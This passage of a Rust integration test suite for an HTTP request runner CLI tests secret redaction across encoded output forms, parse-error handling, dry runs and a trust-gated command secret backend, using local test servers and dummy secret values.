        value["results"][1]["response"]["body"]
            .as_str()
            .unwrap()
            .contains("Bearer ***")
    );
    assert!(
        value["results"][1]["url"]
            .as_str()
            .unwrap()
            .contains("token=***")
    );

    let recorded = server.requests();
    assert_eq!(recorded.len(), 2);
    assert_eq!(recorded[0].method, "POST");
    assert_eq!(recorded[0].body, "{\"user\":\"me\"}");
    assert_eq!(recorded[1].method, "GET");
    assert_eq!(
        recorded[1].headers.get("authorization").map(String::as_str),
        Some("Bearer tok-secret-9f3a")
    );

    // Human output also redacts the captured token.
    let out = suzi(dir.path(), &["run", "chain.http"]);
    assert_eq!(out.status.code(), Some(0));
    assert!(!stdout(&out).contains("tok-secret-9f3a"));
    assert!(!stderr(&out).contains("tok-secret-9f3a"));
}

const TRICKY_SECRET: &str = "pa ss\"q\\w-9f3a";

fn assert_no_tricky_leak(stdout_js: &str, stderr_js: &str, context: &str) {
    let leaks = [
        TRICKY_SECRET.to_string(),
        "pa%20ss%22q\\w-9f3a".to_string(),
        "pa%20ss%22q/w-9f3a".to_string(),
        "pa ss\\\"q\\\\w-9f3a".to_string(),
        "pa%20ss%22q\\\\w-9f3a".to_string(),
        "pa%20ss%22q%5Cw-9f3a".to_string(),
    ];
    for leak in leaks {
        assert!(
            !stdout_js.contains(&leak) && !stderr_js.contains(&leak),
            "{context} leaked {leak:?}: stdout={stdout_js:?} stderr={stderr_js:?}"
        );
    }
}

#[test]
fn secret_list_json_has_names_only() {
    let dir = TestDir::new("secretlistjson");
    let list = || {
        let out = suzi(dir.path(), &["secret", "list", "--json"]);
        assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
        assert!(!stdout(&out).contains("dummy-listed-value"));
        json(&out)
    };
    assert_eq!(list(), serde_json::json!({"secrets": []}));
    dir.write(
        ".suzi/secrets.local.toml",
        "[secrets]\nbeta = \"dummy-listed-value-1\"\nalpha = \"dummy-listed-value-2\"\n",
    );
    assert_eq!(list(), serde_json::json!({"secrets": ["alpha", "beta"]}));
}

#[test]
fn malformed_store_error_hides_secret_value() {
    let dir = TestDir::new("malformedstore");
    dir.write(
        ".suzi/secrets.local.toml",
        "[secrets]\napi = \"super-secret-value\n",
    );
    let out = suzi(dir.path(), &["secret", "list"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let err = stderr(&out);
    assert!(err.contains("failed to parse"), "{err}");
    assert!(err.contains("line 2, column"), "{err}");
    assert!(!err.contains("super-secret-value"), "{err}");
    let out = suzi(dir.path(), &["secret", "list", "--error-json"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let envelopes = error_envelopes(&out);
    assert_eq!(envelopes.len(), 1, "{}", stderr(&out));
    assert_eq!(envelopes[0]["error"]["code"], "config");
    let file = envelopes[0]["error"]["context"]["file"]
        .as_str()
        .unwrap_or_else(|| panic!("{}", stderr(&out)));
    assert!(file.ends_with(".suzi/secrets.local.toml"), "{file}");
    assert_eq!(envelopes[0]["error"]["context"]["line"], 2);
    assert!(envelopes[0]["error"]["context"]["column"].is_number());
    assert!(!stderr(&out).contains("super-secret-value"));

    dir.write(".suzi/secrets.local.toml", "[secrets]\napi = 123456789\n");
    let out = suzi(dir.path(), &["secret", "list"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(!stderr(&out).contains("123456789"), "{}", stderr(&out));

    dir.write("x.http", "GET http://127.0.0.1:1/x\n");
    let out = suzi(dir.path(), &["run", "x.http", "--dry-run"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    assert!(!stderr(&out).contains("123456789"), "{}", stderr(&out));

    dir.write(".suzi/secrets.local.toml", "[secrets]\napi = \"päss\" x\n");
    let out = suzi(dir.path(), &["secret", "list"]);
    assert_eq!(out.status.code(), Some(2));
    let err = stderr(&out);
    assert!(err.contains("line 2, column 14"), "{err}");
    assert!(!err.contains("päss"), "{err}");
}

#[test]
fn redacts_normalized_path_backslash_with_json_escaped_slashes() {
    let dir = TestDir::new("phpslash");
    let server = TestServer::start();
    let secret = r"a\bc";
    dir.write(
        "php.http",
        &format!(
            "# @name php\n# @assert status == 200\nGET {}/redact-php/start/{{{{secret:it_path}}}}\n",
            server.base()
        ),
    );
    let leaks = [
        secret,
        r"a\/bc",
        r"a\u002fbc",
        r"a\u002Fbc",
        r"a%2Fbc",
        r"a\\\/bc",
        r"a\\u002fbc",
    ];
    let out = suzi_with_env(
        dir.path(),
        &["run", "php.http", "--json"],
        &[("SUZI_SECRET_IT_PATH", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let stdout_text = stdout(&out);
    let stderr_text = stderr(&out);
    for leak in leaks {
        assert!(
            !stdout_text.contains(leak) && !stderr_text.contains(leak),
            "stdout/stderr leaked sensitive data"
        );
    }
    let value = json(&out);
    let result = &value["results"][0];
    assert!(result["url"].as_str().unwrap().contains("***"), "{result}");
    let body = result["response"]["body"].as_str().unwrap();
    assert_eq!(body.matches("***").count(), 3, "{body}");
    for leak in leaks {
        assert!(!body.contains(leak), "response body leaked sensitive data");
    }

    let recorded = server.requests();
    assert_eq!(recorded.len(), 1);
    assert_eq!(recorded[0].target, "/redact-php/start/a/bc");
}

#[test]
fn redacts_url_encoded_and_json_escaped_secret_forms() {
    let dir = TestDir::new("encodedredact");
    let server = TestServer::start();
    dir.write(
        "echo.http",
        &format!(
            "\
# @name echo
# @assert status == 200
GET {}/redact-echo?t={{{{secret:tricky}}}}
X-Custom: {{{{secret:tricky}}}}

{{\"v\":\"{{{{secret:tricky}}}}\"}}

###
# @name path
# @assert status == 200
GET {}/redact-echo/{{{{secret:tricky}}}}
X-Custom: {{{{secret:tricky}}}}
",
            server.base(),
            server.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "echo.http", "--json"],
        &[("SUZI_SECRET_TRICKY", TRICKY_SECRET)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_no_tricky_leak(&stdout(&out), &stderr(&out), "echo run stdout");
    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    for (i, result) in value["results"].as_array().unwrap().iter().enumerate() {
        let url = result["url"].as_str().unwrap();
        assert!(url.contains("***"), "result {i} url: {url}");
        let body = result["response"]["body"].as_str().unwrap();
        assert!(body.contains("***"), "result {i} body: {body}");
        assert_no_tricky_leak(body, "", &format!("result {i} response body"));
        let headers = result["response"]["headers"].as_object().unwrap();
        for (name, header_value) in headers {
            let header_value = header_value.as_str().unwrap();
            assert_no_tricky_leak(
                header_value,
                "",
                &format!("result {i} response header {name}"),
            );
        }
        assert!(headers["x-echo-custom"].as_str().unwrap().contains("***"));
        assert!(headers["x-echo-target"].as_str().unwrap().contains("***"));
    }
    let recorded = server.requests();
    assert_eq!(recorded.len(), 2);
    assert!(
        recorded[0].target.contains("t=pa%20ss%22q\\w-9f3a"),
        "query target: {:?}",
        recorded[0].target
    );
    assert!(
        recorded[1].target.contains("pa%20ss%22q/w-9f3a"),
        "path target: {:?}",
        recorded[1].target
    );
    assert_eq!(
        recorded[0].headers.get("x-custom").map(String::as_str),
        Some(TRICKY_SECRET)
    );

    let out = suzi_with_env(
        dir.path(),
        &["run", "echo.http"],
        &[("SUZI_SECRET_TRICKY", TRICKY_SECRET)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_no_tricky_leak(&stdout(&out), &stderr(&out), "echo run human");
}

#[test]
fn redacts_base64_forms_in_human_json_and_junit_output() {
    let dir = TestDir::new("b64redact");
    let server = TestServer::start();
    let secret = "secret?a>bc?x";
    let captured = "cap?a>bc?z";
    dir.write(
        "b64.http",
        &format!(
            "\
# @name capture
# @capture cap = jsonpath $.captured
GET {}/capture-complex

###
# @name b64
# @assert status == 200
# @assert jsonpath $.secret.json_slash == nope
GET {}/redact-base64
X-Secret: {{{{secret:it_b64}}}}
X-Cap: {{{{cap}}}}
",
            server.base(),
            server.base()
        ),
    );
    let leaks = [
        secret,
        captured,
        "c2VjcmV0P2E+YmM/eA==",
        "c2VjcmV0P2E+YmM/eA",
        "c2VjcmV0P2E-YmM_eA==",
        "c2VjcmV0P2E-YmM_eA",
        r"c2VjcmV0P2E+YmM\/eA==",
        r"c2VjcmV0P2E\u002BYmM\u002feA==",
        "c2VjcmV0P2E%2BYmM%2FeA%3D%3D",
        "Y2FwP2E+YmM/eg==",
        "Y2FwP2E+YmM/eg",
        "Y2FwP2E-YmM_eg==",
        "Y2FwP2E-YmM_eg",
        r"Y2FwP2E+YmM\/eg==",
        r"Y2FwP2E\u002BYmM\u002feg==",
    ];
    let env = [("SUZI_SECRET_IT_B64", secret)];
    let out = suzi_with_env(
        dir.path(),
        &["run", "b64.http", "--json", "--junit", "report.xml"],
        &env,
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let stdout_text = stdout(&out);
    let stderr_text = stderr(&out);
    for leak in leaks {
        assert!(
            !stdout_text.contains(leak) && !stderr_text.contains(leak),
            "json output leaked sensitive data"
        );
    }
    let value = json(&out);
    let results = value["results"].as_array().unwrap();
    assert_eq!(results.len(), 2);
    assert_eq!(results[0]["response"]["body"], r#"{"captured":"***"}"#);
    let body = results[1]["response"]["body"].as_str().unwrap();
    let parsed: Value = serde_json::from_str(body).unwrap();
    for section in ["secret", "cap"] {
        for field in parsed[section].as_object().unwrap().values() {
            assert_eq!(field, "***", "{section}: {parsed}");
        }
    }
    assert_eq!(results[1]["assertions"][0]["passed"], true);
    assert_eq!(results[1]["assertions"][1]["passed"], false);
    assert_eq!(results[1]["assertions"][1]["actual"], "***");

    let xml = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    for leak in leaks {
        assert!(!xml.contains(leak), "junit leaked sensitive data");
    }
    assert!(
        xml.contains("assertion failed: jsonpath $.secret.json_slash == nope (actual: ***)"),
        "{xml}"
    );

    let human = suzi_with_env(dir.path(), &["run", "b64.http"], &env);
    assert_eq!(human.status.code(), Some(1), "stderr: {}", stderr(&human));
    let human_stdout = stdout(&human);
    let human_stderr = stderr(&human);
    for leak in leaks {
        assert!(
            !human_stdout.contains(leak) && !human_stderr.contains(leak),
            "human output leaked sensitive data"
        );
    }
    assert!(human_stdout.contains("(actual: ***)"), "{human_stdout}");
    assert!(
        human_stdout.contains("Summary: 1 passed, 1 failed, 2 total"),
        "{human_stdout}"
    );
    assert_eq!(server.request_count(), 4);
}

#[test]
fn redacts_alternate_json_escapes_and_lowercase_percent_escapes() {
    let dir = TestDir::new("altescapes");
    let server = TestServer::start();
    let slash = "abc/def";
    let uni = "päss";
    let tag = "a<b&c";
    let plus = "a+b";
    let gson = "x=y'z";
    let quote = "pa\"ss";
    let backtick = "a`b";
    let eq_apos = "a=b'c";
    let eq_lt = "a=b<c";
    let eq_amp = "a=b&c";
    let component = "pa ss@!w";
    let leaks = [
        slash,
        "abc\\/def",
        uni,
        "p\\u00e4ss",
        "p\\u00E4ss",
        tag,
        "a\\u003cb\\u0026c",
        plus,
        "a\\u002Bb",
        gson,
        "x\\u003dy\\u0027z",
        "abc%2fdef",
        "p%c3%a4ss",
        quote,
        "pa\\u0022ss",
        backtick,
        "a\\u0060b",
        eq_apos,
        "a=b\\u0027c",
        eq_lt,
        "a=b\\u003cc",
        "a=b\\u003Cc",
        eq_amp,
        "a=b\\u0026c",
        component,
        "pa%20ss%40!w",
    ];
    dir.write(
        "alt.http",
        &format!(
            "\
# @name alt
# @assert status == 200
POST {}/redact-alt
Content-Type: application/json
X-Quote: {{{{secret:it_quote}}}}
X-Backtick: {{{{secret:it_backtick}}}}
X-EqApos: {{{{secret:it_eq_apos}}}}
X-EqLt: {{{{secret:it_eq_lt}}}}
X-EqAmp: {{{{secret:it_eq_amp}}}}
X-Component: {{{{secret:it_component}}}}

{{\"a\":\"{{{{secret:it_slash}}}}\",\"u\":\"{{{{secret:it_uni}}}}\",\"t\":\"{{{{secret:it_tag}}}}\",\"p\":\"{{{{secret:it_plus}}}}\",\"g\":\"{{{{secret:it_gson}}}}\"}}
",
            server.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "alt.http", "--json"],
        &[
            ("SUZI_SECRET_IT_SLASH", slash),
            ("SUZI_SECRET_IT_UNI", uni),
            ("SUZI_SECRET_IT_TAG", tag),
            ("SUZI_SECRET_IT_PLUS", plus),
            ("SUZI_SECRET_IT_GSON", gson),
            ("SUZI_SECRET_IT_QUOTE", quote),
            ("SUZI_SECRET_IT_BACKTICK", backtick),
            ("SUZI_SECRET_IT_EQ_APOS", eq_apos),
            ("SUZI_SECRET_IT_EQ_LT", eq_lt),
            ("SUZI_SECRET_IT_EQ_AMP", eq_amp),
            ("SUZI_SECRET_IT_COMPONENT", component),
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let stdout_text = stdout(&out);
    let stderr_text = stderr(&out);
    for leak in leaks {
        assert!(
            !stdout_text.contains(leak) && !stderr_text.contains(leak),
            "stdout/stderr leaked {leak:?}: stdout={stdout_text:?} stderr={stderr_text:?}"
        );
    }
    let value = json(&out);
    let body = value["results"][0]["response"]["body"].as_str().unwrap();
    for leak in leaks {
        assert!(
            !body.contains(leak),
            "response body leaked {leak:?}: {body}"
        );
    }
    assert_eq!(body.matches("***").count(), 15, "body: {body}");
    assert_eq!(server.request_count(), 1);
}

#[test]
fn connection_error_redacts_encoded_secret_forms() {
    let dir = TestDir::new("encodedconnerr");
    let closed_addr = {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        listener.local_addr().unwrap()
    };
    dir.write(
        "err.http",
        &format!("GET http://{closed_addr}/x?t={{{{secret:tricky}}}}\n"),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "err.http", "--json"],
        &[("SUZI_SECRET_TRICKY", TRICKY_SECRET)],
    );
    assert_eq!(out.status.code(), Some(1));
    assert_no_tricky_leak(&stdout(&out), &stderr(&out), "connection error");
    let value = json(&out);
    let err = value["results"][0]["error"].as_str().unwrap();
    assert!(err.contains("request failed"), "{err}");
}

#[test]
fn missing_secret_and_missing_var_zero_http_calls() {
    let dir = TestDir::new("missing");
    let server = TestServer::start();
    dir.write(
        "missing-secret.http",
        &format!("GET {}/x?t={{{{secret:nope_xyz}}}}\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "missing-secret.http"]);
    assert_eq!(out.status.code(), Some(1));
    let text = stdout(&out);
    assert!(text.contains("FAIL  missing-secret#1  "), "{}", text);
    assert!(text.contains("missing secret `nope_xyz`"));
    assert!(text.contains("SUZI_SECRET_NOPE_XYZ"));
    assert!(text.contains("available captures: none"));
    assert_eq!(server.request_count(), 0);

    dir.write(
        "missing-var.http",
        &format!("GET {}/x?t={{{{missing_var_xyz}}}}\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "missing-var.http", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let value = json(&out);
    assert_eq!(value["summary"]["failed"], 1);
    let err = value["results"][0]["error"].as_str().unwrap();
    assert!(err.contains("missing variable `missing_var_xyz`"));
    assert!(err.contains("environment variable `missing_var_xyz`"));
    assert_eq!(server.request_count(), 0);
}

#[test]
fn dry_run_masks_secret_and_resolves_plain_values() {
    let dir = TestDir::new("dryrun");
    let server = TestServer::start();
    dir.write(
        "dry.http",
        "\
# @name dry
GET {{BASE_URL}}/x?token={{secret:dry_tok}}
Authorization: Bearer {{secret:dry_tok}}

{\"body_secret\":\"{{secret:dry_tok}}\"}
",
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "dry.http", "--dry-run"],
        &[
            ("BASE_URL", &server.base()),
            ("SUZI_SECRET_DRY_TOK", "dry-secret-abc"),
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    let expected_url = format!("GET {}/x?token=***", server.base());
    assert!(text.contains("DRY-RUN  dry\n"), "{}", text);
    assert!(text.contains(&expected_url), "{}", text);
    assert!(text.contains("  Authorization: Bearer ***\n"), "{}", text);
    assert!(text.contains("  {\"body_secret\":\"***\"}\n"), "{}", text);
    assert!(
        text.contains("Summary: 1 passed, 0 failed, 1 total\n"),
        "{}",
        text
    );
    assert!(!text.contains("dry-secret-abc"));
    assert_eq!(server.request_count(), 0);
}

#[test]
fn file_level_variables_work_end_to_end() {
    let dir = TestDir::new("filevars");
    let server = TestServer::start();
    dir.write(
        "api.http",
        &format!(
            "\
@base = {}
@who = alice
@override = from-file
# @name first
GET {{{{base}}}}/redact-echo?q={{{{who}}}}&s={{{{secret:api_token}}}}
X-Custom: {{{{override}}}} {{{{who}}}}
Authorization: Bearer {{{{secret:api_token}}}}

body={{{{who}}}}&env={{{{ENV_ONLY}}}}
###
# @name second
# @assert status == 200
GET {{{{base}}}}/status/200
",
            server.base()
        ),
    );
    let secret = "filevars-secret-xyz";
    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json"],
        &[
            ("SUZI_SECRET_API_TOKEN", secret),
            ("override", "from-env"),
            ("ENV_ONLY", "env-only-val"),
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    let first_url = doc["results"][0]["url"].as_str().unwrap();
    assert!(first_url.contains("q=alice"), "{first_url}");
    assert!(first_url.contains("s=***"), "{first_url}");
    let rendered = stdout(&out);
    assert!(!rendered.contains(secret), "{rendered}");
    assert!(rendered.contains("q=alice"), "{rendered}");

    let recorded = server.requests();
    assert_eq!(recorded.len(), 2);
    assert_eq!(
        recorded[0].target,
        format!("/redact-echo?q=alice&s={secret}")
    );
    assert_eq!(
        recorded[0].headers.get("x-custom").map(String::as_str),
        Some("from-file alice")
    );
    assert_eq!(
        recorded[0].headers.get("authorization"),
        Some(&format!("Bearer {secret}"))
    );
    assert_eq!(recorded[0].body, "body=alice&env=env-only-val");
    assert_eq!(recorded[1].target, "/status/200");

    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--dry-run"],
        &[
            ("SUZI_SECRET_API_TOKEN", secret),
            ("override", "from-env"),
            ("ENV_ONLY", "env-only-val"),
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    assert!(
        text.contains(&format!("GET {}/redact-echo?q=alice&s=***", server.base())),
        "{text}"
    );
    assert!(text.contains("  X-Custom: from-file alice\n"), "{text}");
    assert!(text.contains("  body=alice&env=env-only-val\n"), "{text}");
    assert_eq!(server.request_count(), 2);
}

#[test]
fn directory_summary_counts_and_default_path() {
    let dir = TestDir::new("dirrun");
    let server = TestServer::start();
    dir.write(
        "a.http",
        &format!(
            "# @assert status == 200\nGET {}/status/200\n",
            server.base()
        ),
    );
    dir.write(
        "sub/b.http",
        &format!(
            "# @assert status == 200\nGET {}/status/201\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 2, "passed": 1, "failed": 1})
    );
    let files: Vec<&str> = value["results"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| r["file"].as_str().unwrap())
        .collect();
    assert_eq!(files, vec!["a.http", "sub/b.http"]);
}

#[test]
fn empty_directory_exit_2() {
    let dir = TestDir::new("emptydir");
    fs::create_dir_all(dir.path().join("empty")).unwrap();
    let out = suzi(dir.path(), &["run", "empty", "--json"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    assert!(stderr(&out).contains("no .http files found in directory `empty`"));
}

#[test]
fn parse_error_anywhere_exit_2_zero_requests() {
    let dir = TestDir::new("parse");
    let server = TestServer::start();
    dir.write(
        "a-good.http",
        &format!("GET {}/status/200\n", server.base()),
    );
    dir.write("z-bad.http", "GET\n");
    let out = suzi(dir.path(), &["run", ".", "--json"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    assert!(
        stderr(&out).contains("z-bad.http:1:"),
        "stderr: {}",
        stderr(&out)
    );
    assert_eq!(server.request_count(), 0);
}

#[test]
fn invalid_header_or_method_parse_errors_exit_2_zero_requests_live_and_dry_run() {
    let dir = TestDir::new("parsevalidation");
    let server = TestServer::start();
    dir.write(
        "a-good.http",
        &format!("GET {}/status/200\n", server.base()),
    );
    let bad_cases = [
        (
            "invalid header name",
            format!("GET {}/header-echo\nBad Name: x\n", server.base()),
            2,
        ),
        (
            "control header value",
            format!("GET {}/header-echo\nX-Bad: a\u{1}b\n", server.base()),
            2,
        ),
        (
            "non-ascii header value",
            format!("GET {}/header-echo\nX-Bad: caf\u{e9}\n", server.base()),
            2,
        ),
        (
            "lowercase method",
            format!("get {}/header-echo\n", server.base()),
            1,
        ),
    ];
    for (label, bad, line) in bad_cases {
        dir.write("z-bad.http", &bad);
        for args in [vec!["run", "."], vec!["run", ".", "--dry-run"]] {
            let out = suzi(dir.path(), &args);
            assert_eq!(
                out.status.code(),
                Some(2),
                "{label} {args:?}: stderr: {}",
                stderr(&out)
            );
            assert_eq!(stdout(&out), "", "{label} {args:?}");
            let err = stderr(&out);
            assert!(
                err.contains(&format!("z-bad.http:{line}:")),
                "{label}: {err}"
            );
            assert_eq!(server.request_count(), 0, "{label} {args:?}");
        }
    }
}

#[test]
fn token_method_m_search_runs_and_sends() {
    let dir = TestDir::new("msearch");
    let server = TestServer::start();
    dir.write(
        "msearch.http",
        &format!(
            "# @name search\n# @assert status == 200\nM-SEARCH {}/header-echo\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "msearch.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["method"], "M-SEARCH");
    assert_eq!(doc["results"][0]["status"], 200);
    let recorded = server.requests();
    assert_eq!(recorded.len(), 1);
    assert_eq!(recorded[0].method, "M-SEARCH");
}

#[test]
fn fail_fast_stops_after_first_failure() {
    let dir = TestDir::new("failfast");
    let server = TestServer::start();
    dir.write(
        "ff.http",
        &format!(
            "\
# @name first
# @assert status == 500
GET {}/status/200

###
# @name second
GET {}/status/200
",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "ff.http", "--fail-fast", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 1, "passed": 0, "failed": 1})
    );
    assert_eq!(server.request_count(), 1);

    let out = suzi(dir.path(), &["run", "ff.http", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 2, "passed": 1, "failed": 1})
    );
    assert_eq!(server.request_count(), 3);
}

#[test]
fn json_shape_optional_fields_and_truncation() {
    let dir = TestDir::new("jsonshape");
    let server = TestServer::start();
    dir.write("big.http", &format!("GET {}/big\n", server.base()));
    let out = suzi(dir.path(), &["run", "big.http", "--json"]);
    assert_eq!(out.status.code(), Some(0));
    let value = json(&out);
    let result = value["results"][0].as_object().unwrap();
    for key in [
        "file",
        "name",
        "method",
        "url",
        "status",
        "duration_ms",
        "assertions",
        "error",
        "response",
    ] {
        assert!(result.contains_key(key), "missing key {key}");
    }
    assert_eq!(result["status"], 200);
    assert!(result["error"].is_null());
    assert_eq!(result["assertions"], serde_json::json!([]));
    let response = result["response"].as_object().unwrap();
    assert_eq!(response["status"], 200);
    assert_eq!(response["truncated"], true);
    let body = response["body"].as_str().unwrap();
    assert_eq!(body.len(), 4096);
    assert_eq!(response["headers"]["content-type"], "text/plain");
    assert_eq!(response["headers"]["set-cookie"], "a=***, b=***");
    assert_eq!(
        response["headers"]["set-cookie"].as_str().unwrap(),
        "a=***, b=***"
    );
}

#[test]
fn env_precedence_store_gitignore_and_secret_commands() {
    let dir = TestDir::new("secrets");
    let server = TestServer::start();
    let out = suzi_piped(
        dir.path(),
        &["secret", "set", "api_token"],
        "store-secret-111\n",
    );
    assert_eq!(out.status.code(), Some(0));
    assert_eq!(stdout(&out), "api_token\n");
    assert!(!stdout(&out).contains("store-secret-111"));

    let out = suzi_piped(dir.path(), &["secret", "set", "zeta"], "z-value\n");
    assert_eq!(out.status.code(), Some(0));
    let out = suzi(dir.path(), &["secret", "list"]);
    assert_eq!(out.status.code(), Some(0));
    assert_eq!(stdout(&out), "api_token\nzeta\n");

    assert_eq!(
        fs::read_to_string(dir.path().join(".suzi/.gitignore")).unwrap(),
        "secrets.local.toml\n"
    );
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(dir.path().join(".suzi/secrets.local.toml"))
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600);
    }

    dir.write(
        "token.http",
        &format!(
            "GET {}/echo?token={{{{secret:api_token}}}}\n",
            server.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "token.http", "--json"],
        &[("SUZI_SECRET_API_TOKEN", "env-secret-222")],
    );
    assert_eq!(out.status.code(), Some(0));
    assert!(!stdout(&out).contains("env-secret-222"));
    assert!(!stdout(&out).contains("store-secret-111"));
    let value = json(&out);
    assert!(
        value["results"][0]["url"]
            .as_str()
            .unwrap()
            .contains("token=***")
    );
    let last = server.requests().last().cloned().unwrap();
    assert!(last.target.contains("token=env-secret-222"));

    let out = suzi(dir.path(), &["run", "token.http", "--json"]);
    assert_eq!(out.status.code(), Some(0));
    assert!(!stdout(&out).contains("store-secret-111"));
    let last = server.requests().last().cloned().unwrap();
    assert!(last.target.contains("token=store-secret-111"));
}

#[cfg(unix)]
#[test]
fn command_secret_backend_requires_trust_runs_once_and_honors_env_precedence() {
    use std::os::unix::fs::PermissionsExt;

    let dir = TestDir::new("command-secret");
    let server = TestServer::start();
    let xdg = dir.path().join("xdg");
    let xdg_str = xdg.to_str().unwrap();
    let script = dir.path().join("fetch-token.sh");
    let log = dir.path().join("calls.log");
    dir.write(
        "fetch-token.sh",
        "#!/bin/sh\nprintf 'x' >> \"$1\"\nprintf 'command-secret-991\\n'\n",
    );
    fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).unwrap();
    let config = format!(
        "[secrets]\nbackend = \"command\"\n\n[secrets.commands]\napi_token = [\"{}\", \"{}\"]\n",
        script.display(),
        log.display()
    );
    dir.write("suzi.toml", &config);
    let request = format!(
        "# @name first\n# @assert status == 200\nGET {}/redact-echo?token={{{{secret:api_token}}}}\n\n###\n# @name second\n# @assert status == 200\nGET {}/redact-echo?token={{{{secret:api_token}}}}\n",
        server.base(),
        server.base()
    );
    dir.write("api.http", &request);

    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(2), "{}", stderr(&out));
    let err = stderr(&out);
    assert!(
        err.contains("not trusted") && err.contains("suzi trust --config suzi.toml"),
        "{err}"
    );
    assert!(!log.exists(), "untrusted command ran");
    assert_eq!(server.request_count(), 0);

    let out = suzi_with_env(dir.path(), &["trust"], &[("XDG_CONFIG_HOME", xdg_str)]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert_eq!(stdout(&out), "trusted suzi.toml\n");
    let trust_file = xdg.join("suzi/trust.toml");
    assert!(trust_file.is_file(), "trust hash missing");
    assert!(!dir.path().join("trust.toml").exists());
    assert!(!dir.path().join("suzi/trust.toml").exists());

    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json", "--jobs", "2"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert_eq!(fs::read_to_string(&log).unwrap(), "x");
    assert_eq!(server.request_count(), 2);
    let rendered = stdout(&out) + &stderr(&out);
    assert!(!rendered.contains("command-secret-991"), "{rendered}");
    let document: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert!(
        document["results"][0]["url"]
            .as_str()
            .unwrap()
            .contains("token=***")
    );

    let out = suzi_with_env(
        dir.path(),
        &["secret", "list", "--json"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert_eq!(stdout(&out), "{\"secrets\":[\"api_token\"]}\n");
    assert_eq!(fs::read_to_string(&log).unwrap(), "x");

    let out = suzi_with_env(
        dir.path(),
        &["config", "show", "--json"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let shown: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(shown["settings"]["secret_backend"], "command");
    assert_eq!(
        shown["settings"]["secret_commands"]["api_token"][0],
        script.display().to_string()
    );
    assert_eq!(fs::read_to_string(&log).unwrap(), "x");

    let out = suzi_with_env(
        dir.path(),
        &["secret", "set", "api_token"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(2), "{}", stderr(&out));
    assert!(stderr(&out).contains("read-only"), "{}", stderr(&out));

    // Environment values win and never run the command.
    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--request", "first", "--json"],
        &[
            ("XDG_CONFIG_HOME", xdg_str),
            ("SUZI_TRUST", "0"),
            ("SUZI_SECRET_API_TOKEN", "env-override-secret-778"),
        ],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert_eq!(fs::read_to_string(&log).unwrap(), "x");
    assert!(!stdout(&out).contains("env-override-secret-778"));
